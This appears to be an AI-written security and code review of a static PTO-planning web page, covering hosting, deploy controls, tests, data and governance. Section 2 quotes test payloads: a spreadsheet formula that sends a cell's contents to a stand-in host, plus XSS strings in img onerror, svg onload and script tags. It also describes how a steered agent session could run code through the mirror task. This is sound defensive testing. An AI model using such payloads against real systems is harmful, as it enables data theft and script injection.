# Project and code review at 2.0: functions, maturity, management, governance, security

Chat 98, 12/21/2026, at commit `9d79dc9` (live page v2.0.60, published and deployed), by Claude Fable 5.2. Report only: nothing
in `build/`, `site/`, the backlog or the page changed. Every experiment ran on a copy outside the clone, in headless Chrome
(playwright), against the deployed files of `site/` served locally with the headers of `site/_headers`, and against
https://ptomaxxer.com/ itself for the hosting checks. The generated sweep was not run. Proposals are Lief's to rule on; none is built.

Read in full: the scenarios, storage, Open and Save code (`script.js` 3169-3583), the balance and accrual ledger (303-429),
Print, PDF, Export and the plan picture (2690-2832), `build/build.sh`, `build/scripts/assemble.py`, `tools/publish-prep`,
`tools/deploy`, `tools/hooks/*`, `tools/tests/run`, `tools/mirror/*`, `verify-commit` in `tools/pto`, `wrangler.jsonc`,
`site/_headers`, the chat 75 review, and the findings of the chat 56, 58 and 83 reviews. The rest of `script.js` (404 KB) was not read line by line: it
was covered by a linter, by V8 coverage of the named cases, by a read of every HTML sink, and by the experiments below.

Baseline: the build takes 1.7 s; engine 23, Auto-plan 21 and the 53 named page cases pass (39 s); `pto check` is consistent
(494 rows, 494 decision files). A rebuild of v2.0.60's commit gives sha256 `9d1b4f5b...e6bb5f`: the same as `deploys.tsv`,
as `site/index.html`, and as the 1,343,584 bytes ptomaxxer.com served on 12/21/2026.

## Summary

| Part | High | Medium | Low | Notes |
|---|---|---|---|---|
| Security and hosting | 0 | 2 | 7 | No way found to run script in the page or to make it send anything. The two Mediums are outside the page: what a push to `main` can do |
| Code | 0 | 1 | 3 | No wrong-result defect found. 3,000 damaged plans files and 2,000 random plans: no error, no wrong figure |
| Tests | 0 | 2 | 1 | The hook tests a frozen data block, not the data that ships; no test opens, saves or exports a file |
| Data | 0 | 0 | 0 | The federal holidays of 2027 to 2029 match the statute's rules. The license gate (PTO-122) is open, as recorded |
| Management and governance | 0 | 2 | 4 | The record is strong and the deploy is reproducible; production runs ahead of Lief's check |

Of the 17 rows the chat 75 review produced (PTO-328 to 344): 12 Done, 1 Merged, 2 Rejected, 2 Open at 2.1 and 2.9.

## 1. What the tool is, and how mature each part is

One page, no server, no account: a PTO planner for a US employee, three years (2027 to 2029), four plans.

| Part | What it does | Maturity | Why |
|---|---|---|---|
| Planner core | PTO days, the chevron cards, breaks, Auto Maxxer's four strategies, Basic and Advanced | High | 53 named cases, 96% of the card engine and 92% of Auto-plan run under them; the rules are written (`docs/pto-rules.md`) |
| Balance | Granted or accrued by payday, carryover with a use-by date, Prorate, a renewal day, hours, part days, Blackout | Medium-High | The two ledgers agree at every PTO year's end in 2,000 random plans (E8); hours, Prorate and the renewal day are a week old |
| Schedules and holidays | Federal, Bank, Core, All; 9/80 and rotating shifts; 50 states' closings | Medium | Federal verified here. State closings are one model's reading of one page (STATE gap 1); no test runs a state's days |
| Event catalog | 6,743 events, sources, attributions | Medium | No duplicate id, none without a day. 887 of 1,168 attests verified; license gate open (PTO-122) |
| Files in and out | Save As, Open, .ics, Google CSV, PDF, the plan picture, Print, the HR request | Medium-Low | They work by hand; no automated case runs any of them (T2); S3 and S4 are in these paths |
| Timeline and Year | Stacked plans, zoom, twelve months | Medium | 65% run under the cases; drawn output checked by eye only |
| Hosting | Cloudflare static assets, a strict policy header, HSTS | High | Every header verified on the live site; live equals the ledger |
| Process | Backlog, decisions, hooks, publish and deploy ledgers | High on paper, Medium in force | Nothing on the server side enforces it (S1) |

## 2. Security and hosting

| id | Sev | Status | Where | What |
|---|---|---|---|---|
| S1 | Medium | Confirmed | `wrangler.jsonc`, `tools/pto` verify-commit | Any push to `main` that changes `site/` goes to production; nothing checks what it holds |
| S2 | Medium | Confirmed by reading | `tools/mirror/mirror.cmd`, `hidden.vbs` | The hourly mirror task runs a script the repository can change, on Lief's computer |
| S3 | Low | Confirmed | `calFile`, `csv` (2718-2740) | The Google CSV writes a name that starts with `=` as a formula |
| S4 | Low | Confirmed | `scnApply` 3313, 3319 | A reminder's or a break's name from a file is read at any length, control characters included |
| S5 | Low | Confirmed; STATE gap 6 | `scnWrite` 3355 | Storage that refuses: the page works, nothing is kept, nothing says so |
| S6 | Low | Confirmed | Cloudflare | Network Error Logging is on: a failed load is reported to `a.nel.cloudflare.com` |
| S7 | Low | Confirmed | `build/static/_headers` | `interest-cohort=()` writes a console error on every load in Chrome |
| S8 | Low | Confirmed | `build/vendor/jspdf.umd.min.js` | jsPDF 2.5.1 (01/2022); 4.2.1 is current and about ten advisories lie between |
| S9 | Low | Seen | hosting | No `security.txt`; a 404 has no body; no Cross-Origin-Opener-Policy |

**S1. Production is one unguarded push away.** Cloudflare deploys on any push to `main` that changes `site/*`. `main` has no
protection (GitHub answers that a private repository on the free plan cannot have it), there is no workflow, and the hooks
are local: a clone without `pto install` has none. `verify-commit` lets a `chore:` commit change `site/` freely, and
neither a hook nor `pto check` compares `site/index.html` with `deploys.tsv`. Today they agree (measured). What would close
it, smallest first:
1. `pto check` fails when sha256 of `site/index.html` is not the last line of `deploys.tsv`.
2. `verify-commit` takes a change under `site/` only in `chore: deploy <label>` with `deploys.tsv` staged.
3. A GitHub workflow on push that runs `pto check` and rebuilds the deployed label: it cannot stop a push, it reports one.
4. Or Cloudflare watches a `production` branch, so a deploy is a second, deliberate push.

**S2. The mirror runs repository code.** The Windows task runs `wscript hidden.vbs`, which runs `mirror.cmd pull`, both
from inside `Downloads\PTO_Maxxer`, and the pull it performs replaces both. A commit to either file therefore runs under
Lief's Windows account, with no window, within the hour. Push access is his sessions and his GitHub account; a session
steered by text it read on the web (the harvest agents read outside pages) is the realistic path. Not inspected on
his computer: a session never touches the mirror. Smallest fix: `mirror.cmd install` copies the two files to a folder
outside the clone and points the task there; or the task runs `git -C <folder> pull --ff-only origin main` and no script.

**S3.** A plans file with a break named `=HYPERLINK("http://example.invalid/?"&A1,"Memorial Day")` was opened and exported:
the CSV cell holds the formula, quoted but live in Excel and Sheets (E6). It needs a file from someone else, so Low; PTO-343
(a second person's plan) would make such files ordinary. Fix: `csv()` puts `'` before a cell that starts with `=`, `+`,
`-`, `@`, a tab or a return.

**S4.** The page's own fields cap a plan's name at 16, a Blackout row at 24, a pre-approved title at 40 and a reminder at
60. `scnApply` applies the first three to a file and not the last, nor a break's name. Measured: a bare carriage return in a
break's name reaches `SUMMARY` in the .ics unescaped; a 6 MB name opens with "Opened big.json.", after which nothing is
stored and a reload shows four empty plans (E14). Fix: both names sliced to the field's length and stripped of control
characters on the way in; the .ics `esc` drops `\r`.

**S5.** With `setItem` throwing, `getItem` throwing, or no `localStorage` at all, the page loads and plans without an error
and without a word (E6). It is STATE gap 6; S4 shows a file can cause it. One line where the "calendar now runs" line
stands (`#moved`) would do: "This browser is not keeping your plans. Use Save As."

**S6.** Every response carries `nel` and `report-to`. On a failed request a visitor's browser sends a report to Cloudflare.
The Privacy text names Cloudflare's server logs and says no web beacons are used. Offered: Network Error Logging off in the
Cloudflare dashboard (Network), which removes both headers. It is his account's setting.

**S7.** Chrome: "Error with Permissions-Policy header: Unrecognized feature: 'interest-cohort'." The feature was withdrawn.
Drop the token; `browsing-topics=()` is its successor if the intent is kept.

**S8.** The page calls `text`, `splitTextToSize`, `addImage` with its own canvas, and `output("arraybuffer")`. The
advisories read (AcroForm, `addJS`, `addMetadata`, the new-window outputs, crafted BMP, GIF and PNG input) are in none of
those with a user's input, so no exposure was found; a scanner will flag the version. Replace it when Print is next
touched, and run the PDF fallback by hand after.

### Checked, no finding

- Live equals ledger equals rebuild (above). The policy header, `nosniff`, `no-referrer` and HSTS are on every path tried,
  the 404 included; `www` and `http` redirect; `_headers` and `_redirects` are not served; the page is sent as 399,771
  bytes (brotli).
- No request leaves the origin through load, Auto Maxxer, the tabs, the menu, Print, Export, the Timeline (E1, E3).
- Script injection: a plans file carrying `"><img src=x onerror=...>`, an `<svg onload>` and a `<script>` in every text
  field it has (plan names, reminders, break names and keys, Blackout rows, pre-approved titles, the state, the theme, the
  start entry, the strategy, the sums), opened, walked through every pane, window and view, then read back from storage
  on a fresh load: nothing ran, no element was made (E3). The 50 HTML sinks were listed and scanned: wherever a typed name
  was seen it passes `esc` or `textContent`.
- 3,000 plans files damaged at random (types swapped, fields removed, impossible dates, `__proto__` keys): 2,937 opened,
  63 refused with the message, no error, no fallback to the defaults, no figure that was not a number (E4).
- No token or key of a common format in the tree or in 1,366 commits. Outside links carry `noopener noreferrer` and come from the build's tables.
- Two tabs on two plans keep both (CR-01 holds). Eight time zones from Pago Pago to Kiritimati draw one calendar (E5).

## 3. Code

| id | Sev | Status | Where | What |
|---|---|---|---|---|
| C1 | Medium | Measured | `build/page/script.js` | One 404 KB file, 3,583 lines, about 714 named functions in one scope; it is clean, and costly to read |
| C2 | Low | Confirmed | `script.js` | Ten unused symbols, one repeated key |
| C3 | Low | Measured | load, `ptoChanged` | A mid phone: 2.5 s to interactive (1.6 s at chat 75), 140 to 170 ms a day click |
| C4 | Low | Confirmed | `renderSugs`, after 12/31/2029 | Past the window the page still reads "No bridges next to your holidays" (C6 of chat 75, the date moved) |

**C1.** Sixteen lines are over 400 characters, the longest 826; names are one to four letters; comments carry each rule's
history ("until v2.0.36"). ESLint's recommended set finds no undefined name and nothing unreachable, which is unusual for a
file this size, and the input checks in `scnApply` are thorough (section 2). So the code is sound and it is not readable
by a person at any useful speed: only a session maintains it, and each session pays for `page-notes.md` (109 KB) and
`pto-rules.md` (53 KB) before it changes a line. That is a choice, not a defect. What would keep it sound for little: the
linter in `tools/tests/run` (under two seconds), so "no undefined, no unused" is held by the hook and not by care.
Splitting the file is not proposed: it buys nothing while sessions are the only maintainers.

**C2.** Unused: `aLink` (104), `viewOnly` (284), `schedSig` (808), `breakAt` (1674), `mine` (1899), `AUTOCANDS` (2038),
`ly` (2493), `u` and `n` (2577), `from` (3432). `free` is written twice in one object (2423, 2424), harmless.

**C3.** Chrome's CPU throttle, the deployed page, 390px (E7):

| | To interactive | A day click | Timeline, first open |
|---|---|---|---|
| Desktop | 0.7 s | 24 to 30 ms | 95 ms |
| 4x slower (a mid phone) | 2.5 s | 143 to 171 ms | 554 ms |
| 6x slower (a low phone) | 3.5 s | 93 to 250 ms | 527 ms |

The page builds 1,102 day cells and 15,300 elements at load for three years while one shows; the data block is 713 KB of
the 1.34 MB. The third year is the growth since chat 75. `docs/reviews/mobile-performance-1.0.md` found lazy months do
not help a click; they were not measured against load. Reported, nothing proposed.

### Checked, no finding

- 2,000 random valid plans (granted and accrued, each pay cycle, Prorate, a renewal day, a use-by date, hours, part
  days, Blackout rows, a 9/80, rotating shifts, up to 25 PTO days): no error; no NaN, undefined or null on screen; the
  balance and the accrual forecast agree at the end of every PTO year, 5,908 year-ends, to within a millionth of a day
  (one case sat on that rounding edge) (E8).
- The clock at 06/15/2027, 12/31/2027 23:59, 02/29/2028, 12/31/2029, 01/05/2030 and 06/01/2031: no error.
- axe-core (WCAG 2.1 A and AA), 24 states, both themes, 1440 and 390px: no contrast failure, no overflow. Two rules fire,
  both ruled before: text not in the name (payday cells, B2; new instance: the Range button `#rng-b`) and the Reset inside
  a panel's summary (B3, kept on his word).

## 4. Tests

| id | Sev | Status | What |
|---|---|---|---|
| T1 | Medium | Confirmed | The hook runs the page cases on the frozen 2027-2028 block; with the tables that ship, 4 of 53 checks fail |
| T2 | Medium | Measured | The named cases run 80% of `script.js`; no case opens, saves, exports or prints anything |
| T3 | Low | Seen | The tests need a global playwright and Chrome at no pinned version; there is no `package.json` |

**T1.** `PTO_DATA=source node tools/tests/page.js --named` fails N6b (twice), Y3 and T-02. All four come from the window,
not from a defect: with 2029 in the page, Christmas Eve has a workday (Monday 12/24/2029), so by E5 it reads On Calendar in
every year, where the case expects On Planner; Y3 and T-02 expect a two-year window. The consequence is the finding: a
commit that changes `build/source` passes a test that does not read it, and no automated check has run 2029 or the
shipped tables. Offered: the four cases made aware of the window, and one data pass in the hook on the tables as built:
the page loads without error, and the federal days equal the dates the statute's rules give (E5 holds that check).

**T2.** V8 coverage over the 53 cases: 80% of the script's bytes and 78% of its functions ran. By part: the card engine
96%, Auto-plan 92%, balance 95%, the calendar 99%; the Timeline 65%, part days 53%, search 22%. Never run: `openTake`
(Open), `diskSave` (Save As), `calFile` (.ics, CSV), `printPdf`, `planCanvas` (the plan picture, 7 KB),
`planLines` (the planner's details), the Print window, a plan's rename and Copy to. S3 and S4 were found in exactly those.
Offered: about eight named cases, seconds each: Save As then Open reads back the same plan; a refused file says why; the
.ics parses (CRLF, 75 octets, escapes) and the CSV's cells are inert; the PDF fallback returns a PDF; the picture draws.
This is not the sweep.

## 5. Data

- Federal holidays: the 33 days of 2027 to 2029 as observed (New Year's Day 2028 on 12/31/2027), computed from 5 U.S.C.
  6103's rules, are all in the default schedule. Its only other rows are two holidays' own Sunday dates and 01/01/2030 in
  the lead-out (E5).
- 6,743 events: no duplicate id, none without a day, none outside the window. Events that share a name and a day are one
  per country or state, as intended.
- Recorded and open, not new: the license gate (PTO-122, at 2.6) stands behind a page that is public; `reuse-assessment.md`
  groups some sources as non-commercial only, the menu holds a Ko-fi link, and rows PTO-356 to 360 (3.0) are commercial.
  Its open questions 1 and 2 belong before any of those rows. This is not legal advice.
- Recorded and open: About reads "Free and open source under the MIT License. Source code: github.com/aiscifi/PTO_Maxxer".
  The repository is private, so the link fails for every visitor (R1 of chat 75, logged on PTO-122). Offered until it
  opens: About names the license without the link.

## 6. Management and governance

| id | Sev | What |
|---|---|---|
| G1 | Medium | Production runs ahead of Lief's check: 46 deploys in all, 22 in the last three days; v2.0.60 is live and STATE waits on his check of it |
| G2 | Medium | One maintainer of each kind: sessions write all the code, Lief holds every account. The record covers the first; nothing written covers the second |
| G3 | Low | The decision queue: about fifteen items wait on Lief in STATE, the oldest from chats 58, 75, 77 and 78 |
| G4 | Low | Reference drift: six docs date from chat 13 (STATE gap 4); README names two skills, there are three |
| G5 | Low | The record's own weight: `decisions/` is 9,254 lines, `page-notes.md` 109 KB; 738 of 1,366 commits are `chore:` |
| G6 | Low | Built files are tracked: `site/index.html` (1.34 MB) 46 times, `build/work/data2.js`; `.git` is 22 MB at six weeks |

**What is strong.** Every row has its reasoning; `pto check` holds the record consistent; a publish and a deploy each leave
a line that names a commit; any label can be rebuilt to the byte (verified for v2.0.60). The chat 75 review's rows were
closed, not shelved. Rules that Lief set are written once (`CLAUDE.md`, 83 lines) and the hooks refuse what breaks them.
Few projects of any size can show that.

**G1.** 1,366 commits and 300 publishes in six weeks; "2.0" at week six, 60 publishes inside it. Each deploy is checked by
the session that built it, on the artifact, then goes live; Lief's own check follows. The artifact is already the staging
page. Offered: "deploy" on his acceptance of a label, or once a day; and 2.0 held until T1, T2 and the S rows are in, so
the label says what the tests can back.

**G2.** Not verifiable from here, so stated as questions for him and not as findings: two-factor sign-in on GitHub,
Cloudflare, the registrar and the Claude account; who else could renew ptomaxxer.com; whether `ptomaxxer@gmail.com` has a
recovery address. The mirror on his disk is a good second copy of the repository (subject to S2).

**G3.** Offered: one sitting to rule or reject each waiting item; a rejected one leaves the list and STATE gets shorter.

Ruled by Lief, chat 99 (12/22/2026). G1: deploy only when he says deploy (CLAUDE.md already holds it). G2: two-factor
sign-in is on for GitHub and Cloudflare; he alone can renew ptomaxxer.com; `ptomaxxer@gmail.com` has a recovery address
(the registrar is his Cloudflare account, PTO-052; the Claude account not answered). G3: done in that sitting: each waiting item is an open row at 2.1 or
later (PTO-031, 212, 253, 356 to 360, 410, 498 to 502), to be decided as the 2.x work reaches it.

**G5.** The cost is paid at every open and before every page change. Offered: `page-notes.md` cut to the names the code
has now (git holds what each version built).

## Proposed rows

Added on Lief's word, chat 98 (12/21/2026), as PTO-487 to PTO-496 at version 2.0R, in the order below; the About point is a
row of its own (PTO-496), not a note on PTO-122. The last line is no row.

| Area | Title | From |
|---|---|---|
| Maintenance | Deploy guard: `pto check` holds `site/index.html` to `deploys.tsv`; `site/` changes only in `chore: deploy` | S1 |
| Maintenance | The mirror task runs from outside the clone | S2 |
| Export | CSV cells inert; names from a file capped and cleaned; the .ics drops a carriage return | S3, S4 |
| UX | One line when the browser is not keeping the plans | S5 |
| Release | `_headers` without `interest-cohort`; Network Error Logging off (his dashboard); a `security.txt` | S6, S7, S9 |
| Maintenance | jsPDF 4.2.1 | S8 |
| Maintenance | Named cases for Open, Save As, .ics, CSV, the PDF, the plan picture and the planner's details | T2 |
| Maintenance | A data pass in the hook on the tables as built; the four window-bound cases made window-aware | T1 |
| Maintenance | The linter in `tools/tests/run`; ten unused symbols out | C1, C2 |
| Release | Into PTO-122, no new row: About without the repository link until it opens | section 5 |
| - | No row, his word: deploy on his acceptance of a label | G1 |

## What was not done

- No real phone, no Safari or Firefox, no screen reader. The sweep was not run.
- Cloudflare's dashboard, the GitHub account's settings and the task on Lief's computer were not seen; S2 is from the files.
- `script.js` outside the three parts named at the top was not read line by line; `tools/pto` only in `verify-commit`.
- The 2029 state closings, the sports dates and the event links were not checked against their sources.
- No legal review.

## The experiments

Kept in `docs/reviews/review-2.0-exp/` so a fix can be measured with the script that found it. `h.js` serves `site/` with
its headers; run any of them as `NODE_PATH=$(npm root -g) node docs/reviews/review-2.0-exp/e6.js`.

| Script | What it measures |
|---|---|
| `e1.js` | Load: requests, console, element counts |
| `e3.js` | Script injection through a plans file and through storage |
| `e4.js` | 3,000 damaged plans files through Open |
| `e5.js` | Federal holidays against the rules; eight time zones; six clock positions |
| `e6.js` | CSV and .ics with hostile names; storage that refuses; two tabs |
| `e7.js` | Speed at 1x, 4x and 6x CPU |
| `e8.js` | 2,000 random plans: the two ledgers at each PTO year's end |
| `e13.js` | axe-core in 24 states (needs `npm i axe-core`; `AXE=<path to axe.min.js>`) |
| `e14.js` | A plans file over the storage quota |
| `cov.js`, `cov-patch.py` | Coverage of the named cases: the patch wraps `tools/tests/page-lib.js` in a copy, `cov.js` reads the result |
